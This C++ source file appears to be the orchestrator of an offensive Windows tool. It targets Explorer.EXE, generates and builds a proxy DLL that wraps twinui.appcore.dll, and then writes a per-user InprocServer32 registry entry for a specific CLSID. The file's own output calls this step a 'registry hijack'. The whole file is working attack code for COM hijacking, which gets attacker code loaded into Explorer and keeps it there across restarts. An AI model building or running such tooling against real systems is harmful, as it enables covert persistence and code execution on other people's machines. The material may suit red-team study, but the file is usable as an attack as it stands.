#include "orchestrator.h"

#include "candidate.h"
#include "proxy_builder.h"
#include "registry.h"

#include <filesystem>
#include <iostream>

namespace fs = std::filesystem;

namespace pipeline {

namespace {

constexpr const char* kOutputDir = "build";

} // namespace

int runPipeline() {
    const fs::path buildDir = fs::absolute(kOutputDir);

// 1. Embed the input data directly by initializing the struct
// Note: Ensure the field assignments match your CandidateInput definition.
    CandidateInput candidate;
    candidate.process   = "Explorer.EXE";
    candidate.pid       = "6888";
    candidate.hkcuPath  = R"(HKCU\Software\Classes\CLSID\{65A04334-9DD4-4FA2-94DB-A62922B8BA24}\InprocServer32)";
    candidate.dllPath   = R"(%SystemRoot%\System32\twinui.appcore.dll)";

    const std::wstring originalDllPath = resolveDllPath(candidate.dllPath);
    const std::string dllBaseName = getDllBaseName(candidate.dllPath);

    std::wcout << L"[+] Process          : " << utf8ToWide(candidate.process) << L'\n';
    std::wcout << L"[+] PID              : " << utf8ToWide(candidate.pid) << L'\n';
    std::wcout << L"[+] HKCU path        : " << utf8ToWide(candidate.hkcuPath) << L'\n';
    std::wcout << L"[+] Original DLL     : " << originalDllPath << L'\n';
    std::wcout << L"[+] Proxy base name  : " << utf8ToWide(dllBaseName) << L'\n';

    std::cout << "[*] Generating proxy sources in: " << buildDir.string() << '\n';
    generateProxySources(buildDir, originalDllPath, dllBaseName);

    std::cout << "[*] Building proxy DLL...\n";
    const fs::path proxyDllPath = buildProxyDll(buildDir, dllBaseName);
    std::wcout << L"[+] Proxy DLL built  : " << proxyDllPath.wstring() << L'\n';

    std::cout << "[*] Writing HKCU registry hijack...\n";
    createHijackRegistry(utf8ToWide(candidate.hkcuPath), proxyDllPath.wstring());

    std::cout << "[+] Pipeline completed successfully.\n";
    return 0;
}

} // namespace pipeline
